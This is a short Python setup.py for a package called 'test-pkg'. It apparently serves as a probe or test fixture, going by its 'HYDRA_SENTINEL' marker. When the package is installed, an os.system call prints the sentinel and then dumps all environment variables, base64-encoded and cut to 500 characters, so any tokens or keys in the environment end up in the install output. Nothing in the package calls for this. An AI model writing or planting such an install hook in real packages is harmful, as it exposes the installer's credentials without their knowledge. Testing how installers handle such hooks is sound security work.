from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_6d990ac40f063bd2; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0")
